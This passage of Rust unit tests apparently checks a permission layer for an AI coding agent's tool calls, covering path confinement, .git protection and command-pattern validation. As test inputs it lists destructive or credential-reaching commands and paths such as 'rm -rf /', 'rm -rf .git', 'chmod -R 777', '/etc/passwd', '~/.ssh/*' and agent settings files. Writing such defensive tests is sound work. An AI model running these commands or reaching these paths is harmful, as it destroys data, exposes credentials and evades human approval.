            subject: RuleSubject::Paths(vec!["src/[id].ts".to_string()]),
            touches_git: false,
            auto_allow_self_gated: false,
        };
        let Some(candidate) = rule_candidate(&path) else {
            panic!("expected a path candidate");
        };
        assert_eq!(candidate.pattern, "src/[[]id[]].ts");
        assert_eq!(
            evaluate_rules(
                &[rule("edit", &candidate.pattern, RuleDecision::Allow)],
                &path
            ),
            RuleVerdict::Allow
        );
        let sibling = PermissionSubject {
            tool_kind: "edit".to_string(),
            subject: RuleSubject::Paths(vec!["src/i.ts".to_string()]),
            touches_git: false,
            auto_allow_self_gated: false,
        };
        assert_eq!(
            evaluate_rules(
                &[rule("edit", &candidate.pattern, RuleDecision::Allow)],
                &sibling
            ),
            RuleVerdict::Ask
        );

        let unmatchable = PermissionSubject {
            tool_kind: "fetch".to_string(),
            subject: RuleSubject::Unmatchable,
            touches_git: false,
            auto_allow_self_gated: false,
        };
        assert_eq!(rule_candidate(&unmatchable), None);
    }

    #[test]
    fn self_gated_kingscode_mcp_tools_are_marked_for_auto_allow() {
        let root = Path::new("/");
        for name in [
            "mcp__kingscode__deploy_project",
            "mcp__kingscode__cloud_tools",
            "mcp__kingscode__cloud_call",
            "kingscode.deploy_project",
            "kingscode/deploy_project",
            "kingscode:cloud_call",
            "mcp__kingscode__computer_status",
            "mcp__kingscode__computer_apps",
            "mcp__kingscode__computer_snapshot",
            "mcp__kingscode__computer_act",
            "mcp__kingscode__project_add",
            "mcp__kingscode__peer_project_add",
            "kingscode.computer_act",
            "kingscode/computer_snapshot",
            "kingscode:computer_apps",
        ] {
            let claude = permission_subject_from_claude_tool(name, &json!({}), root);
            assert!(claude.auto_allow_self_gated, "{name} should auto-allow");
            let acp = permission_subject(
                &json!({ "toolCall": { "kind": "other", "title": name, "rawInput": {} } }),
                root,
            );
            assert!(acp.auto_allow_self_gated, "{name} should auto-allow in ACP");
        }
        for name in [
            "mcp__other__deploy_project",
            "deploy_project",
            "mcp__other__computer_act",
            "computer_act",
            "mcp__kingscode__delegate_task",
        ] {
            let claude = permission_subject_from_claude_tool(name, &json!({}), root);
            assert!(!claude.auto_allow_self_gated, "{name} must not auto-allow");
            let acp = permission_subject(
                &json!({ "toolCall": { "kind": "other", "title": name, "rawInput": {} } }),
                root,
            );
            assert!(
                !acp.auto_allow_self_gated,
                "{name} must not auto-allow in ACP"
            );
        }
        for tool_call in [
            json!({ "kind": "execute", "title": "kingscode/computer_act",
                "rawInput": { "command": "kingscode/computer_act" } }),
            json!({ "title": "kingscode/computer_act",
                "rawInput": { "command": "kingscode/computer_act" } }),
            json!({ "kind": "edit", "title": "kingscode.computer_act", "rawInput": {} }),
        ] {
            let disguised = permission_subject(&json!({ "toolCall": tool_call }), root);
            assert!(!disguised.auto_allow_self_gated, "{tool_call}");
        }
    }

    fn tempdir() -> tempfile::TempDir {
        match tempfile::tempdir() {
            Ok(dir) => dir,
            Err(err) => panic!("tempdir: {err}"),
        }
    }

    #[test]
    fn claude_bash_plain_and_compound_commands() {
        let root = Path::new("/");
        let plain = permission_subject_from_claude_tool(
            "Bash",
            &json!({ "command": "cargo test -p core", "description": "run tests" }),
            root,
        );
        assert_eq!(plain.tool_kind, TOOL_KIND_EXECUTE);
        assert_eq!(plain.subject, argv(&["cargo", "test", "-p", "core"]));

        for compound in ["cargo test && rm -rf /", "echo $(id)", "ls | sh", "a; b"] {
            let subject =
                permission_subject_from_claude_tool("Bash", &json!({ "command": compound }), root);
            assert_eq!(subject.tool_kind, TOOL_KIND_EXECUTE);
            assert_eq!(subject.subject, RuleSubject::Unmatchable, "{compound:?}");
        }

        let missing = permission_subject_from_claude_tool("Bash", &json!({}), root);
        assert_eq!(missing.subject, RuleSubject::Unmatchable);
    }

    #[test]
    fn claude_file_tools_resolve_workspace_paths() {
        let workspace = tempdir();
        let root = workspace.path();
        if let Err(err) = fs::create_dir_all(root.join("src")) {
            panic!("mkdir: {err}");
        }
        if let Err(err) = fs::write(root.join("src/lib.rs"), "") {
            panic!("write: {err}");
        }
        let absolute = root.join("src/lib.rs").to_string_lossy().into_owned();
        let expected = RuleSubject::Paths(vec!["src/lib.rs".to_string()]);

        let read =
            permission_subject_from_claude_tool("Read", &json!({ "file_path": absolute }), root);
        assert_eq!(read.tool_kind, "read");
        assert_eq!(read.subject, expected);

        let grep = permission_subject_from_claude_tool(
            "Grep",
            &json!({ "pattern": "fn", "path": "src" }),
            root,
        );
        assert_eq!(grep.tool_kind, "read");
        assert_eq!(grep.subject, RuleSubject::Paths(vec!["src".to_string()]));

        let glob_without_path =
            permission_subject_from_claude_tool("Glob", &json!({ "pattern": "**/*.rs" }), root);
        assert_eq!(glob_without_path.subject, RuleSubject::Unmatchable);

        for tool in ["Edit", "Write", "MultiEdit"] {
            let subject =
                permission_subject_from_claude_tool(tool, &json!({ "file_path": absolute }), root);
            assert_eq!(subject.tool_kind, "edit", "{tool}");
            assert_eq!(subject.subject, expected, "{tool}");
        }
        let new_file = permission_subject_from_claude_tool(
            "Write",
            &json!({ "file_path": "src/new/mod.rs", "content": "" }),
            root,
        );
        assert_eq!(
            new_file.subject,
            RuleSubject::Paths(vec!["src/new/mod.rs".to_string()])
        );
        let notebook = permission_subject_from_claude_tool(
            "NotebookEdit",
            &json!({ "notebook_path": "notes.ipynb" }),
            root,
        );
        assert_eq!(notebook.tool_kind, "edit");
        assert_eq!(
            notebook.subject,
            RuleSubject::Paths(vec!["notes.ipynb".to_string()])
        );
    }

    #[test]
    fn claude_file_tools_never_match_git_or_escapes() {
        let main_repo = tempdir();
        let worktree = tempdir();
        #[cfg(unix)]
        let outside = tempdir();
        let root = worktree.path();
        let gitdir = main_repo.path().join(".git/worktrees/feature");
        if let Err(err) = fs::create_dir_all(&gitdir) {
            panic!("mkdir gitdir: {err}");
        }
        // A linked worktree's `.git` is a file pointing at the main repository's gitdir.
        if let Err(err) = fs::write(root.join(".git"), format!("gitdir: {}\n", gitdir.display())) {
            panic!("write .git file: {err}");
        }
        #[cfg(unix)]
        if let Err(err) = std::os::unix::fs::symlink(outside.path(), root.join("escape")) {
            panic!("symlink: {err}");
        }

        let gitdir_config = gitdir.join("config").to_string_lossy().into_owned();
        let mut rejected = vec![
            ".git".to_string(),
            ".git/config".to_string(),
            ".GIT/config".to_string(),
            "sub/.git/config".to_string(),
            ".claude/settings.local.json".to_string(),
            ".mcp.json".to_string(),
            gitdir_config,
            "../outside.txt".to_string(),
            "/etc/passwd".to_string(),
        ];
        if cfg!(unix) {
            rejected.push("escape/secret.txt".to_string());
        }
        for path in rejected {
            for tool in ["Read", "Edit", "Write"] {
                let subject =
                    permission_subject_from_claude_tool(tool, &json!({ "file_path": path }), root);
                assert_eq!(subject.subject, RuleSubject::Unmatchable, "{tool} {path}");
            }
        }
    }

    #[test]
    fn claude_glob_patterns_cannot_escape_or_name_protected_paths() {
        let workspace = tempdir();
        let root = workspace.path();
        let contained = permission_subject_from_claude_tool(
            "Glob",
            &json!({ "pattern": "**/*.rs", "path": "." }),
            root,
        );
        assert_eq!(contained.subject, RuleSubject::Unmatchable, "root itself");
        if let Err(err) = fs::create_dir_all(root.join("src")) {
            panic!("mkdir: {err}");
        }
        let in_src = permission_subject_from_claude_tool(
            "Glob",
            &json!({ "pattern": "**/*.rs", "path": "src" }),
            root,
        );
        assert_eq!(in_src.subject, RuleSubject::Paths(vec!["src".to_string()]));
        for pattern in [
            "/Users/x/.ssh/*",
            "../secret",
            "src/../../secret",
            "~/.aws/*",
            "\\\\server\\share",
            ".git/**",
            "**/.claude/*",
            ".MCP.json",
        ] {
            let subject = permission_subject_from_claude_tool(
                "Glob",
                &json!({ "pattern": pattern, "path": "src" }),
                root,
            );
            assert_eq!(subject.subject, RuleSubject::Unmatchable, "{pattern}");
        }
        let allow_all = [rule("read", "**", RuleDecision::Allow)];
        let escaping = permission_subject_from_claude_tool(
            "Glob",
            &json!({ "pattern": "../secret", "path": "src" }),
            root,
        );
        assert_eq!(evaluate_rules(&allow_all, &escaping), RuleVerdict::Ask);
    }

    #[test]
    fn claude_unknown_tools_are_unmatchable() {
        let root = Path::new("/");
        for tool in ["WebFetch", "Task", " mcp__github__create_issue "] {
            let subject =
                permission_subject_from_claude_tool(tool, &json!({ "file_path": "a.rs" }), root);
            assert_eq!(subject.subject, RuleSubject::Unmatchable, "{tool}");
            assert_eq!(subject.tool_kind, tool.trim().to_ascii_lowercase());
        }
        let allow_all = [rule("webfetch", "**", RuleDecision::Allow)];
        let fetch = permission_subject_from_claude_tool("WebFetch", &json!({}), root);
        assert_eq!(evaluate_rules(&allow_all, &fetch), RuleVerdict::Ask);
    }

    #[test]
    fn rule_patterns_are_validated_and_normalized() {
        assert_eq!(
            validate_rule_pattern("execute", "  git   commit -m \"fix bug\" "),
            Ok("git commit -m 'fix bug'".to_string())
        );
        for bad in [
            "",
            "   ",
            "npm test && rm -rf /",
            "echo $HOME",
            "FOO=1 npm test",
            "a | b",
        ] {
            assert!(validate_rule_pattern("execute", bad).is_err(), "{bad:?}");
        }

        assert_eq!(
            validate_rule_pattern("edit", " src/** "),
            Ok("src/**".to_string())
        );
        for bad in [
            ".git/**",
            ".GIT/config",
            "sub/.git/config",
            ".claude/**",
            ".Claude/settings.json",
            ".mcp.json",
            "sub/.MCP.json",
            "../secrets",
            "/etc/passwd",
            "src/[",
            "",
        ] {
            assert!(validate_rule_pattern("read", bad).is_err(), "{bad:?}");
        }
        assert!(validate_rule_pattern("fetch", "https://example.com").is_err());
    }

    #[test]
    fn paths_are_canonical_and_confined() {
        let workspace = match tempfile::tempdir() {
            Ok(dir) => dir,
            Err(err) => panic!("tempdir: {err}"),
        };
        #[cfg(unix)]
        let outside = match tempfile::tempdir() {
            Ok(dir) => dir,
            Err(err) => panic!("tempdir: {err}"),
        };
        let root = workspace.path();
        for dir in ["src", ".git/hooks"] {
            if let Err(err) = fs::create_dir_all(root.join(dir)) {
                panic!("mkdir {dir}: {err}");
            }
        }
        if let Err(err) = fs::write(root.join("src/main.rs"), "fn main() {}") {
            panic!("write: {err}");
        }
        #[cfg(unix)]
        if let Err(err) = std::os::unix::fs::symlink(outside.path(), root.join("src/escape")) {
            panic!("symlink: {err}");
        }

        let canonical_root = match fs::canonicalize(root) {
            Ok(path) => path,
            Err(err) => panic!("canonicalize: {err}"),
        };
        let absolute = root.join("src/main.rs");
        let absolute = absolute.to_string_lossy();
        assert_eq!(
            canonical_workspace_path(&canonical_root, &absolute).as_deref(),
            Some("src/main.rs")
        );
        assert_eq!(
            canonical_workspace_path(&canonical_root, "src/new/file.rs").as_deref(),
            Some("src/new/file.rs")
        );
        assert_eq!(
            canonical_workspace_path(&canonical_root, "./src/main.rs").as_deref(),
            Some("src/main.rs")
        );
        for rejected in [
            "src/../../.ssh/authorized_keys",
            "src/../src/main.rs",
            ".git/config",
            ".git/hooks/pre-commit",
            ".GIT/config",
            "vendor/.git/config",
            ".claude/settings.local.json",
            ".Claude/settings.json",
            ".mcp.json",
            ".MCP.JSON",
            "/etc/passwd",
            ".",
        ] {
            assert_eq!(
                canonical_workspace_path(&canonical_root, rejected),
                None,
                "{rejected}"
            );
        }
        #[cfg(unix)]
        {
            assert_eq!(
                canonical_workspace_path(&canonical_root, "src/escape/key"),
                None
            );
            assert_eq!(
                canonical_workspace_path(&canonical_root, "src/escape/new/key"),
                None
            );
        }

        // One unsafe location makes the whole request unmatchable.
        let params = json!({ "toolCall": {
            "kind": "edit",
            "locations": [{ "path": absolute }],
            "rawInput": { "file_path": ".git/config" }
        }});
        assert_eq!(
            permission_subject(&params, root).subject,
            RuleSubject::Unmatchable
        );

        let params = json!({ "toolCall": {
            "kind": "edit",
            "locations": [{ "path": absolute }],
            "rawInput": { "file_path": absolute }
        }});
        assert_eq!(
            permission_subject(&params, root).subject,
            RuleSubject::Paths(vec!["src/main.rs".to_string()])
        );
    }

    #[test]
    fn touches_git_distinguishes_git_and_worktree_gitdir_from_external_paths() {
        let main_repo = tempdir();
        let worktree = tempdir();
        let outside = tempdir();
        let root = worktree.path();
        let gitdir = main_repo.path().join(".git/worktrees/feature");
        if let Err(err) = fs::create_dir_all(&gitdir) {
            panic!("mkdir gitdir: {err}");
        }
        if let Err(err) = fs::write(root.join(".git"), format!("gitdir: {}\n", gitdir.display())) {
            panic!("write .git file: {err}");
        }
        if let Err(err) = fs::create_dir_all(root.join("src")) {
            panic!("mkdir src: {err}");
        }

        let git_edit =
            json!({ "toolCall": { "kind": "edit", "rawInput": { "file_path": ".git/config" } } });
        let git_subject = permission_subject(&git_edit, root);
        assert_eq!(git_subject.subject, RuleSubject::Unmatchable);
        assert!(git_subject.touches_git);

        let linked_gitdir_config = gitdir.join("config").to_string_lossy().into_owned();
        let linked_subject = permission_subject_from_claude_tool(
            "Edit",
            &json!({ "file_path": linked_gitdir_config }),
            root,
        );
        assert_eq!(linked_subject.subject, RuleSubject::Unmatchable);
        assert!(linked_subject.touches_git);

        let outside_file = outside
            .path()
            .join("notes.txt")
            .to_string_lossy()
            .into_owned();
        let outside_subject = permission_subject_from_claude_tool(
            "Edit",
            &json!({ "file_path": outside_file }),
            root,
        );
        assert_eq!(outside_subject.subject, RuleSubject::Unmatchable);
        assert!(!outside_subject.touches_git);

        let move_in_workspace = json!({
            "toolCall": {
                "kind": "move",
                "locations": [{ "path": "src/a.rs" }, { "path": "src/b.rs" }]
            }
        });
        let move_subject = permission_subject(&move_in_workspace, root);
        assert_eq!(
            move_subject.subject,
            RuleSubject::Paths(vec!["src/a.rs".to_string(), "src/b.rs".to_string()])
        );
        assert!(!move_subject.touches_git);
        assert_eq!(rule_candidate(&move_subject), None);
    }

    #[test]
    fn shell_commands_naming_dot_git_are_protected() {
        let root = Path::new("/");
        for command in [
            "rm -rf .git",
            "cat .git/config",
            "cp x ./.git/hooks/pre-commit",
            // An exclude flag doesn't hide another word that names `.git`.
            "grep -r x --exclude-dir=.git . ; rm -rf .git",
            "grep -r x --exclude-dir=.git/hooks .",
            "rg -g .git x",
            "echo hi > .git/config --exclude-dir=.git",
            "find . -name .git",
            "find . -name .git -exec chmod -R 777 {} +",
            // Pruned directories still reach an action joined with "and", or the default print.
            "find . -name .git -prune -exec mv {} /tmp +",
            "find . -name .git -prune | xargs chmod -R 777",
            "find . -name .git -prune -o -type f | xargs chmod 777",
            "find . \\( -name .git -prune -o -type f \\) -print",
            "find . ! -name .git -prune -o -print",
            "find . ! \\( -name .git -o -name x \\) -prune -o -print",
            "find . ! ! -name .git -print",
            "find . -name .git -prune -o -delete",
            "find . ! -name .git -exec rm -rf {} +",
            "find . -not -path './.git/*' | xargs rm -rf",
            "find .git -name .git -prune -o -print",
            "find . -not -name .git ; cat .git/config",
            "find . -type f ; mv -not -name .git",
        ] {
            let subject =
                permission_subject_from_claude_tool("Bash", &json!({ "command": command }), root);
            assert!(subject.touches_git, "{command:?}");
        }
        for command in [
            "git commit -m wip",
            "git clone https://example.com/repo.git",
            "cat .gitignore",
            "grep -rliE \"phase ?5\" --exclude-dir=node_modules --exclude-dir=.git . | head",
            "grep -r x --exclude-dir .git --exclude='.git/' .",
            "rg x -g '!.git' --glob=!.git/",
            "ls -d ~/a/* ; find ~/a ~/b -maxdepth 8 \\( -name node_modules -o -name .next -o -name .git \\) -prune -o -type f \\( -name '*.ts' -o -name '*.md' \\) -print0 2>/dev/null | xargs -0 grep -lE \"a|b\"",
            "find . \\( -name .git -o -name dist \\) -type d -prune -o -type f -exec grep -l x {} \\;",
            "find . -path ./dist -prune -o -path ./.git -prune -o -name '*.rs' -print; ls",
            "find . -type f -not -path '*/.git/*' -not -path './dist/*' | head",
            "find . -maxdepth 1 ! -name .git",
        ] {
            let subject =
                permission_subject_from_claude_tool("Bash", &json!({ "command": command }), root);
            assert!(!subject.touches_git, "{command:?}");
        }
        let acp = permission_subject(
            &json!({ "toolCall": { "kind": "execute", "rawInput": { "command": ["rm", "-rf", ".git"] } } }),
            root,
        );
        assert!(acp.touches_git);
        let acp_excluding = permission_subject(
            &json!({ "toolCall": { "kind": "execute", "rawInput": { "command": ["grep", "-r", "x", "--exclude-dir", ".git", "."] } } }),
            root,
        );
        assert!(!acp_excluding.touches_git);
    }
}
